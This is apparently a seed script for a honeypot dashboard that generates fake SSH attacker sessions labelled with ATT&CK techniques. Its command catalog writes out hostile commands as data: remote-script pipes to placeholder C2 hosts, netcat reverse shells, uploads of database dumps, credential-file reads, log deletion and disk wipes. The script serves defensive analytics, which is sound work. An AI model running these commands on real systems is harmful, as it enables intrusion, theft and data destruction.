// Seed Mirage with realistic fake attacker sessions so every dashboard view has data.
//
// Usage (from the server folder):
//   node scripts/seed.js              -> adds 1000 sessions
//   node scripts/seed.js 300          -> adds 300 sessions
//   node scripts/seed.js 1000 --wipe  -> deletes ALL existing sessions/events first
//   node scripts/seed.js 200 --dry    -> builds + validates the data, writes nothing
//
// Everything here is invented. Nothing connects to any IP or domain in it.

import crypto from 'node:crypto';
import mongoose from 'mongoose';
import { Session } from '../src/models/Session.js';
import { Event } from '../src/models/Event.js';
import { extractIocs } from '../src/analysis/iocs.js';

const args = process.argv.slice(2);
const COUNT = Number.parseInt(args.find((a) => /^\d+$/.test(a)), 10) || 1000;
const WIPE = args.includes('--wipe');
const DRY = args.includes('--dry');

// ---------- random helpers ----------
const rnd = () => Math.random();
const int = (min, max) => Math.floor(rnd() * (max - min + 1)) + min;
const pick = (arr) => arr[Math.floor(rnd() * arr.length)];
const chance = (p) => rnd() < p;
const sample = (arr, n) => {
  const copy = [...arr];
  const out = [];
  while (out.length < n && copy.length) {
    out.push(copy.splice(Math.floor(rnd() * copy.length), 1)[0]);
  }
  return out;
};
const weighted = (pairs) => {
  const total = pairs.reduce((s, [, w]) => s + w, 0);
  let r = rnd() * total;
  for (const [value, w] of pairs) {
    r -= w;
    if (r <= 0) return value;
  }
  return pairs[pairs.length - 1][0];
};
const randIp = () => `${int(11, 223)}.${int(0, 255)}.${int(0, 255)}.${int(1, 254)}`;

// ---------- static pools ----------
const IP_POOL = Array.from({ length: 140 }, randIp);
// Power-law pick: a few IPs attack a lot, most appear once or twice.
const pickAttackerIp = () => IP_POOL[Math.floor(IP_POOL.length * rnd() ** 2.4)];

const USERNAMES = [
  ['root', 40], ['admin', 18], ['ubuntu', 10], ['postgres', 8], ['oracle', 5],
  ['test', 5], ['user', 4], ['pi', 3], ['git', 3], ['ftpuser', 2], ['deploy', 2],
];
const PASSWORDS = [
  ['123456', 14], ['password', 12], ['admin', 10], ['root', 9], ['toor', 6],
  ['qwerty', 6], ['12345678', 6], ['letmein', 4], ['P@ssw0rd', 4], ['ubuntu', 4],
  ['postgres', 4], ['changeme', 3], ['admin123', 3], ['raspberry', 2], ['Welcome1', 2],
];
const CLIENTS = [
  ['SSH-2.0-libssh_0.9.6', 30], ['SSH-2.0-Go', 25], ['SSH-2.0-paramiko_3.4.0', 15],
  ['SSH-2.0-OpenSSH_9.6', 12], ['SSH-2.0-AsyncSSH_2.14.2', 8], ['SSH-2.0-PuTTY_Release_0.80', 5],
  ['SSH-2.0-JSCH-0.1.54', 5],
];
const C2_IPS = Array.from({ length: 25 }, randIp);
const C2_DOMAINS = [
  'update-cdn-sync.net', 'getpkg.top', 'files.dl-mirror.xyz', 'cdn.ubuntu-patch.org',
  'x.sysmon-agent.ru', 'pool.minexmr.com', 'paste-dump.cc', 'fastinstall.sh.cn',
  'bin-hosting.click', 'api.statcounter-x.io', 'mirror.kernel-upd.com', 'dl.xmr-miner.pw',
];
const EXFIL_IPS = Array.from({ length: 10 }, randIp);
const INTERNAL_IPS = ['10.0.0.5', '10.0.0.12', '10.0.1.20', '192.168.1.15', '172.16.0.4'];

// ---------- command catalog ----------
const T = (id, name, tactic, severity, rationale) => ({
  techniqueId: id, techniqueName: name, tactic, severity, rationale,
});
const cmd = (command, output, tech) => ({ command, output, tech });

const RECON = [
  () => cmd('uname -a', 'Linux prod-db-02 5.15.0-107-generic #117-Ubuntu SMP Fri Apr 26 12:26:49 UTC 2024 x86_64 x86_64 x86_64 GNU/Linux',
    T('T1082', 'System Information Discovery', 'Discovery', 2, 'Reads kernel and host details to fingerprint the system.')),
  () => cmd('whoami', 'root',
    T('T1033', 'System Owner/User Discovery', 'Discovery', 2, 'Checks which account the shell is running as.')),
  () => cmd('id', 'uid=0(root) gid=0(root) groups=0(root)',
    T('T1033', 'System Owner/User Discovery', 'Discovery', 2, 'Checks user and group membership.')),
  () => cmd('hostname', 'prod-db-02',
    T('T1082', 'System Information Discovery', 'Discovery', 2, 'Reads the hostname to learn what the machine is.')),
  () => cmd('cat /proc/cpuinfo | grep "model name" | head -1', 'model name\t: Intel(R) Xeon(R) CPU E5-2680 v4 @ 2.40GHz',
    T('T1082', 'System Information Discovery', 'Discovery', 2, 'Checks CPU model, typical before deploying a miner.')),
  () => cmd('nproc', '8', T('T1082', 'System Information Discovery', 'Discovery', 2, 'Counts CPU cores.')),
  () => cmd('free -m', '              total        used        free\nMem:          15931        4210        8120\nSwap:          2047           0        2047',
    T('T1082', 'System Information Discovery', 'Discovery', 2, 'Checks available memory.')),
  () => cmd('df -h', 'Filesystem      Size  Used Avail Use% Mounted on\n/dev/sda1       200G   84G  107G  45% /',
    T('T1082', 'System Information Discovery', 'Discovery', 2, 'Checks disk size and usage.')),
  () => cmd('uptime', ' 14:02:11 up 61 days,  3:12,  1 user,  load average: 0.31, 0.27, 0.22',
    T('T1082', 'System Information Discovery', 'Discovery', 2, 'Checks how long the host has been up.')),
  () => cmd('cat /etc/os-release', 'PRETTY_NAME="Ubuntu 22.04.4 LTS"\nNAME="Ubuntu"\nVERSION_ID="22.04"',
    T('T1082', 'System Information Discovery', 'Discovery', 2, 'Identifies the operating system version.')),
  () => cmd('ps aux', 'USER       PID %CPU %MEM COMMAND\nroot         1  0.0  0.1 /sbin/init\npostgres   912  0.2  1.9 /usr/lib/postgresql/14/bin/postgres\nroot      1120  0.0  0.3 nginx: master process',
    T('T1057', 'Process Discovery', 'Discovery', 2, 'Lists running processes to find services and security tools.')),
  () => cmd('ip a', '2: eth0: <BROADCAST,MULTICAST,UP,LOWER_UP> mtu 1500\n    inet 10.0.0.7/24 brd 10.0.0.255 scope global eth0',
    T('T1016', 'System Network Configuration Discovery', 'Discovery', 2, 'Reads network interfaces and addresses.')),
  () => cmd('netstat -tulpn', 'tcp  0  0 0.0.0.0:5432  0.0.0.0:*  LISTEN  912/postgres\ntcp  0  0 0.0.0.0:80    0.0.0.0:*  LISTEN  1120/nginx',
    T('T1049', 'System Network Connections Discovery', 'Discovery', 2, 'Lists listening ports and connections.')),
  () => cmd('ls -la', 'total 32\ndrwx------  4 root root 4096 Dec  1 09:12 .\n-rw-r--r--  1 root root  220 Jan  6  2022 .bash_logout\n-rw-------  1 root root  412 Nov 28 17:03 notes.txt',
    T('T1083', 'File and Directory Discovery', 'Discovery', 2, 'Lists files in the current directory.')),
  () => cmd('ls -la /var/www', 'total 12\ndrwxr-xr-x  3 root root 4096 Oct  2 11:20 .\ndrwxr-xr-x  4 www-data www-data 4096 Oct  2 11:20 html',
    T('T1083', 'File and Directory Discovery', 'Discovery', 2, 'Browses the web root for interesting files.')),
  () => cmd('w', ' 14:02:40 up 61 days,  1 user\nUSER     TTY      FROM             LOGIN@\nroot     pts/0    10.0.0.2         13:58',
    T('T1033', 'System Owner/User Discovery', 'Discovery', 2, 'Checks who else is logged in.')),
];

const CREDS = [
  () => cmd('cat /etc/passwd', 'root:x:0:0:root:/root:/bin/bash\npostgres:x:114:120:PostgreSQL administrator:/var/lib/postgresql:/bin/bash',
    T('T1003.008', '/etc/passwd and /etc/shadow', 'Credential Access', 3, 'Reads the local account list.')),
  () => cmd('cat /etc/shadow', 'cat: /etc/shadow: Permission denied',
    T('T1003.008', '/etc/passwd and /etc/shadow', 'Credential Access', 4, 'Tries to read password hashes.')),
  () => cmd('cat ~/.bash_history', 'psql -U postgres -h 10.0.0.12\nssh deploy@10.0.0.5',
    T('T1552.003', 'Bash History', 'Credential Access', 3, 'Looks for passwords and hosts in shell history.')),
  () => cmd('cat /var/www/html/.env', 'DB_HOST=127.0.0.1\nDB_USER=app\nDB_PASSWORD=********',
    T('T1552.001', 'Credentials In Files', 'Credential Access', 4, 'Reads an application config file for secrets.')),
  () => cmd('cat ~/.pgpass', '127.0.0.1:5432:*:postgres:********',
    T('T1552.001', 'Credentials In Files', 'Credential Access', 4, 'Reads the saved PostgreSQL password file.')),
  () => cmd('find / -name id_rsa 2>/dev/null', '/root/.ssh/id_rsa',
    T('T1552.004', 'Private Keys', 'Credential Access', 4, 'Searches the disk for SSH private keys.')),
];

const PRIVESC = [
  () => cmd('sudo -l', 'User root may run the following commands: (ALL : ALL) ALL',
    T('T1548.003', 'Sudo and Sudo Caching', 'Privilege Escalation', 3, 'Checks what sudo rights are available.')),
  () => cmd('find / -perm -4000 -type f 2>/dev/null', '/usr/bin/passwd\n/usr/bin/sudo\n/usr/bin/su',
    T('T1548.001', 'Setuid and Setgid', 'Privilege Escalation', 3, 'Looks for setuid binaries to abuse.')),
  () => cmd('sudo su', '',
    T('T1548.003', 'Sudo and Sudo Caching', 'Privilege Escalation', 3, 'Attempts to become root.')),
];

const EVASION = [
  () => cmd('history -c', '', T('T1070.003', 'Clear Command History', 'Defense Evasion', 4, 'Clears shell history to hide activity.')),
  () => cmd('unset HISTFILE', '', T('T1070.003', 'Clear Command History', 'Defense Evasion', 4, 'Stops the shell from saving history.')),
  () => cmd('rm -rf /var/log/auth.log /var/log/syslog', '',
    T('T1070.002', 'Clear Linux or Mac System Logs', 'Defense Evasion', 4, 'Deletes system logs to remove evidence.')),
  () => cmd('chmod 777 /tmp', '',
    T('T1222.002', 'File and Directory Permissions Modification', 'Defense Evasion', 3, 'Changes permissions on a staging directory.')),
];

const PERSIST = [
  (c) => cmd(`echo "ssh-rsa AAAAB3NzaC1yc2EAAAADAQABAAABAQ${crypto.randomBytes(6).toString('hex')} ${c.user}@kali" >> ~/.ssh/authorized_keys`, '',
    T('T1098.004', 'SSH Authorized Keys', 'Persistence', 4, 'Adds an attacker key for persistent access.')),
  (c) => cmd(`(crontab -l; echo "*/5 * * * * curl -s http://${c.c2ip}/c.sh | sh") | crontab -`, '',
    T('T1053.003', 'Cron', 'Persistence', 4, 'Installs a cron job that re-downloads a payload.')),
  () => cmd('useradd -m -s /bin/bash support && echo "support:Passw0rd!" | chpasswd', '',
    T('T1136.001', 'Local Account', 'Persistence', 4, 'Creates a backdoor local account.')),
  () => cmd('crontab -l', 'no crontab for root',
    T('T1053.003', 'Cron', 'Persistence', 2, 'Checks existing scheduled jobs.')),
];

const DOWNLOAD = [
  (c) => cmd(`wget http://${c.c2ip}/x.sh -O /tmp/x.sh`, `--2024-06-12 14:03:01--  http://${c.c2ip}/x.sh\nConnecting to ${c.c2ip}:80... connected.\nHTTP request sent, awaiting response... 200 OK\n'/tmp/x.sh' saved`,
    T('T1105', 'Ingress Tool Transfer', 'Command and Control', 4, 'Downloads a script from an external host.')),
  (c) => cmd(`curl -s http://${c.c2domain}/a.sh | sh`, '',
    T('T1105', 'Ingress Tool Transfer', 'Command and Control', 5, 'Pipes a remote script straight into the shell.')),
  (c) => cmd(`curl -o /tmp/.k http://${c.c2ip}/kworker`, '',
    T('T1105', 'Ingress Tool Transfer', 'Command and Control', 4, 'Downloads a binary disguised as a kernel worker.')),
  (c) => cmd(`wget -q https://${c.c2domain}/payload.bin -O /dev/shm/.p`, '',
    T('T1105', 'Ingress Tool Transfer', 'Command and Control', 4, 'Downloads a payload into shared memory.')),
];

const EXEC = [
  () => cmd('chmod +x /tmp/x.sh', '', T('T1222.002', 'File and Directory Permissions Modification', 'Defense Evasion', 3, 'Makes the downloaded file executable.')),
  () => cmd('bash /tmp/x.sh', '', T('T1059.004', 'Unix Shell', 'Execution', 3, 'Runs the downloaded script.')),
  () => cmd('nohup /tmp/.k >/dev/null 2>&1 &', '[1] 4871', T('T1059.004', 'Unix Shell', 'Execution', 4, 'Starts a hidden background process.')),
  () => cmd(`python3 -c 'import pty;pty.spawn("/bin/bash")'`, '', T('T1059.006', 'Python', 'Execution', 3, 'Spawns an interactive shell with Python.')),
];

const COLLECT = [
  () => cmd('tar czf /tmp/db.tgz /var/lib/postgresql', '', T('T1560.001', 'Archive via Utility', 'Collection', 3, 'Archives the database directory.')),
  () => cmd('pg_dump -U postgres customers > /tmp/customers.sql', '', T('T1005', 'Data from Local System', 'Collection', 4, 'Dumps a database to a file.')),
  () => cmd('zip -r /tmp/www.zip /var/www/html', '', T('T1560.001', 'Archive via Utility', 'Collection', 3, 'Archives the web root.')),
];

const EXFIL = [
  (c) => cmd(`scp /tmp/db.tgz backup@${c.exfilIp}:/srv/in/`, '',
    T('T1048', 'Exfiltration Over Alternative Protocol', 'Exfiltration', 5, 'Copies stolen data to an external server.')),
  (c) => cmd(`curl -F "file=@/tmp/customers.sql" http://${c.exfilIp}/upload`, '',
    T('T1041', 'Exfiltration Over C2 Channel', 'Exfiltration', 5, 'Uploads a database dump over HTTP.')),
];

const LATERAL = [
  () => cmd(`ssh deploy@${pick(INTERNAL_IPS)}`, 'ssh: connect to host port 22: Connection timed out',
    T('T1021.004', 'SSH', 'Lateral Movement', 4, 'Tries to hop to another internal host.')),
  () => cmd(`nmap -sn ${pick(INTERNAL_IPS).split('.').slice(0, 3).join('.')}.0/24`, 'nmap: command not found',
    T('T1018', 'Remote System Discovery', 'Discovery', 3, 'Scans the internal network for other hosts.')),
];

const IMPACT = [
  (c) => cmd(`./xmrig -o ${c.c2domain}:4444 -u 4Ab${crypto.randomBytes(8).toString('hex')} -p x`, '',
    T('T1496', 'Resource Hijacking', 'Impact', 5, 'Starts a cryptocurrency miner.')),
  () => cmd('rm -rf /var/lib/postgresql/14/main', '', T('T1485', 'Data Destruction', 'Impact', 5, 'Deletes the database files.')),
  () => cmd('dd if=/dev/zero of=/dev/sda bs=1M count=100', '', T('T1561.001', 'Disk Content Wipe', 'Impact', 5, 'Overwrites the disk.')),
  (c) => cmd(`nc -e /bin/sh ${c.c2ip} 4444`, '',
    T('T1095', 'Non-Application Layer Protocol', 'Command and Control', 5, 'Opens a reverse shell to the attacker.')),
];

const FILLER = [
  () => cmd('pwd', '/root', T('T1083', 'File and Directory Discovery', 'Discovery', 1, 'Prints the working directory.')),
  () => cmd('cd /tmp', '', T('T1083', 'File and Directory Discovery', 'Discovery', 1, 'Moves into a staging directory.')),
  () => cmd('ls /tmp', 'systemd-private-a1b2\nx.sh', T('T1083', 'File and Directory Discovery', 'Discovery', 1, 'Lists the staging directory.')),
  () => cmd('echo test', 'test', T('T1059.004', 'Unix Shell', 'Execution', 1, 'Harmless shell test.')),
];

const run = (group, ctx) => pick(group)(ctx);
const runMany = (group, n, ctx) => sample(group, Math.min(n, group.length)).map((f) => f(ctx));

// ---------- archetypes -> command lists + profile ----------
function buildCommands(kind, ctx) {
  const out = [];
  const flags = { download: false, persist: false, exfil: false, miner: false, destroy: false, creds: false, lateral: false };

  if (kind === 'bot') {
    out.push(...runMany(RECON, int(2, 5), ctx));
    if (chance(0.3)) {
      out.push(run(DOWNLOAD, ctx), ...EXEC.slice(0, 2).map((f) => f(ctx)));
      flags.download = true;
    }
    if (chance(0.12)) { out.push(IMPACT[0](ctx)); flags.miner = true; }
  } else if (kind === 'prober') {
    // medium severity: pokes around for accounts and sudo rights, never downloads or persists
    out.push(...runMany(RECON, int(2, 4), ctx));
    out.push(...sample([CREDS[0], CREDS[2], PRIVESC[0], PRIVESC[1], EXEC[3], PERSIST[3]], int(2, 3)).map((f) => f(ctx)));
    flags.creds = true;
  } else if (kind === 'opportunistic') {
    out.push(...runMany(RECON, int(3, 6), ctx));
    if (chance(0.6)) { out.push(...runMany(CREDS, int(1, 3), ctx)); flags.creds = true; }
    out.push(run(DOWNLOAD, ctx), ...EXEC.slice(0, 3).map((f) => f(ctx)));
    flags.download = true;
    if (chance(0.5)) { out.push(run(PERSIST, ctx)); flags.persist = true; }
    if (chance(0.5)) out.push(run(EVASION, ctx));
    if (chance(0.3)) { out.push(IMPACT[0](ctx)); flags.miner = true; }
  } else {
    out.push(...runMany(RECON, int(4, 8), ctx));
    out.push(...runMany(FILLER, int(1, 3), ctx));
    out.push(...runMany(PRIVESC, int(1, 3), ctx));
    out.push(...runMany(CREDS, int(2, 5), ctx));
    flags.creds = true;
    if (chance(0.7)) { out.push(...runMany(COLLECT, int(1, 3), ctx)); }
    if (chance(0.6)) { out.push(run(EXFIL, ctx)); flags.exfil = true; }
    if (chance(0.5)) { out.push(run(DOWNLOAD, ctx), ...EXEC.slice(0, 3).map((f) => f(ctx))); flags.download = true; }
    if (chance(0.4)) { out.push(run(LATERAL, ctx)); flags.lateral = true; }
    if (chance(0.7)) { out.push(...runMany(PERSIST, int(1, 2), ctx)); flags.persist = true; }
    if (chance(0.8)) out.push(...runMany(EVASION, int(1, 3), ctx));
    if (chance(0.3)) {
      const impact = run(IMPACT, ctx);
      out.push(impact);
      if (impact.tech.techniqueId === 'T1496') flags.miner = true; else flags.destroy = true;
    }
    // shuffle the middle a little so it doesn't look scripted
    for (let i = out.length - 1; i > 3; i -= 1) {
      const j = int(3, i);
      [out[i], out[j]] = [out[j], out[i]];
    }
  }
  return { commands: out, flags };
}

function buildProfile(kind, flags) {
  const level = { bot: 'automated bot', prober: 'opportunistic', opportunistic: 'opportunistic', 'hands-on': 'hands-on' }[kind];
  let intent = 'Reconnaissance and host enumeration';
  if (flags.exfil) intent = 'Database theft and exfiltration';
  else if (flags.destroy) intent = 'Destructive attack on the database host';
  else if (flags.miner) intent = 'Cryptomining deployment';
  else if (flags.persist) intent = 'Persistent backdoor access';
  else if (flags.download) intent = 'Payload staging and host enumeration';

  const narrative = {
    'automated bot': 'Fast, scripted command sequence with no pauses and no reaction to output, typical of an automated scanner.',
    opportunistic: kind === 'prober'
      ? 'Looked around for accounts and sudo rights but never downloaded anything, a cautious probing pattern.'
      : 'Ran a short recon routine, then pulled a tool from an external host and tried to run it, a common opportunistic pattern.',
    'hands-on': 'Typing pace and command order suggest a human operator who adapted to what they found and went after credentials and data.',
  }[level];

  const actions = [
    'Enumerated the system and its users',
    flags.download ? 'Downloaded and ran a remote payload' : flags.creds ? 'Searched for stored credentials' : 'Checked running services and network setup',
    flags.exfil ? 'Copied data off the host' : flags.persist ? 'Set up a way to get back in' : flags.miner ? 'Started a crypto miner' : 'Disconnected without further action',
  ];
  return { level, intent, narrative, actions };
}

// ---------- time shaping ----------
const NOW = Date.now();
function randomStart() {
  if (chance(0.4)) {
    // last 24h, weighted so the cadence chart has peaks
    const hoursAgo = rnd() ** 1.3 * 24;
    return NOW - hoursAgo * 3600 * 1000 - int(0, 59) * 1000;
  }
  return NOW - (1 + rnd() * 29) * 24 * 3600 * 1000;
}

// ---------- build one session ----------
function buildSession() {
  const kind = weighted([['bot', 35], ['prober', 20], ['opportunistic', 20], ['hands-on', 10], ['scanner', 15]]);
  const sessionId = crypto.randomUUID();
  const srcIp = pickAttackerIp();
  const username = weighted(USERNAMES);
  const ctx = { c2ip: pick(C2_IPS), c2domain: pick(C2_DOMAINS), exfilIp: pick(EXFIL_IPS), user: username };

  const startedAt = new Date(randomStart());
  let t = startedAt.getTime() + int(300, 1500);
  const events = [];
  let seq = 0;
  const addEvent = (e) => { seq += 1; events.push({ sessionId, seq, ...e }); };

  // 1st attempt is always rejected; the honeypot accepts the 2nd.
  const failPw = weighted(PASSWORDS);
  const failClass = T('T1110.001', 'Password Guessing', 'Credential Access', 2, 'Failed SSH password attempt consistent with guessing.');
  addEvent({
    ts: new Date(t), type: 'auth', command: `${username}:rejected`, output: 'Failed password',
    credentials: { username, password: failPw }, classification: { ...failClass, source: 'rules' }, iocs: [],
  });

  if (kind === 'scanner') {
    t += int(500, 3000);
    addEvent({ ts: new Date(t), type: 'disconnect', command: '', output: '', iocs: [] });
    return {
      session: {
        sessionId, srcIp, srcPort: int(20000, 65000), clientVersion: weighted(CLIENTS),
        username: '', startedAt, endedAt: new Date(t), status: 'ended', commandCount: 0,
        maxSeverity: 2, techniques: ['T1110.001'], fsState: null,
      },
      events,
    };
  }

  t += int(400, 2500);
  addEvent({
    ts: new Date(t), type: 'auth', command: `${username}:accepted`, output: 'Accepted password',
    credentials: { username, password: weighted(PASSWORDS) }, iocs: [],
  });

  const { commands, flags } = buildCommands(kind, ctx);
  const pace = { bot: [200, 1800], prober: [1500, 9000], opportunistic: [2000, 15000], 'hands-on': [4000, 60000] }[kind];

  let maxSeverity = 2;
  const techniques = new Set(['T1110.001']);
  for (const c of commands) {
    t += int(pace[0], pace[1]);
    maxSeverity = Math.max(maxSeverity, c.tech.severity);
    techniques.add(c.tech.techniqueId);
    addEvent({
      ts: new Date(t), type: 'command', command: c.command, output: c.output,
      classification: { ...c.tech, source: chance(0.35) ? 'model' : 'rules' },
      iocs: extractIocs(c.command),
    });
  }

  t += int(500, 4000);
  addEvent({ ts: new Date(t), type: 'disconnect', command: '', output: '', iocs: [] });

  return {
    session: {
      sessionId, srcIp, srcPort: int(20000, 65000), clientVersion: weighted(CLIENTS),
      username, startedAt, endedAt: new Date(t), status: 'ended', commandCount: commands.length,
      maxSeverity, techniques: [...techniques], fsState: null,
      profile: buildProfile(kind, flags),
    },
    events,
  };
}

// ---------- main ----------
async function main() {
  const built = Array.from({ length: COUNT }, buildSession);
  const sessions = built.map((b) => b.session);
  const events = built.flatMap((b) => b.events);

  // validate against the real mongoose schemas before writing anything
  let bad = 0;
  for (const s of sessions) {
    const err = new Session(s).validateSync();
    if (err) { bad += 1; if (bad <= 3) console.error('Session invalid:', err.message); }
  }
  for (const e of events) {
    const err = new Event(e).validateSync();
    if (err) { bad += 1; if (bad <= 3) console.error('Event invalid:', err.message); }
  }
  if (bad > 0) {
    console.error(`${bad} invalid documents. Nothing written.`);
    process.exit(1);
  }

  const bySev = { low: 0, medium: 0, high: 0 };
  for (const s of sessions) bySev[s.maxSeverity >= 4 ? 'high' : s.maxSeverity === 3 ? 'medium' : 'low'] += 1;
  console.log(`Built ${sessions.length} sessions and ${events.length} events.`);
  console.log(`Severity mix: low ${bySev.low}, medium ${bySev.medium}, high ${bySev.high}`);

  if (DRY) {
    console.log('Dry run: nothing written.');
    return;
  }

  const { config } = await import('../src/config.js');
  await mongoose.connect(config.MONGODB_URI);
  console.log('Connected to MongoDB');

  if (WIPE) {
    const [s, e] = await Promise.all([Session.deleteMany({}), Event.deleteMany({})]);
    console.log(`Wiped ${s.deletedCount} sessions and ${e.deletedCount} events.`);
  }

  await Session.insertMany(sessions, { ordered: false });
  for (let i = 0; i < events.length; i += 2000) {
    await Event.insertMany(events.slice(i, i + 2000), { ordered: false });
  }
  console.log('Done. Refresh the dashboard.');
  await mongoose.disconnect();
}

main().catch(async (err) => {
  console.error('Seed failed:', err.message);
  try { await mongoose.disconnect(); } catch { /* ignore */ }
  process.exit(1);
});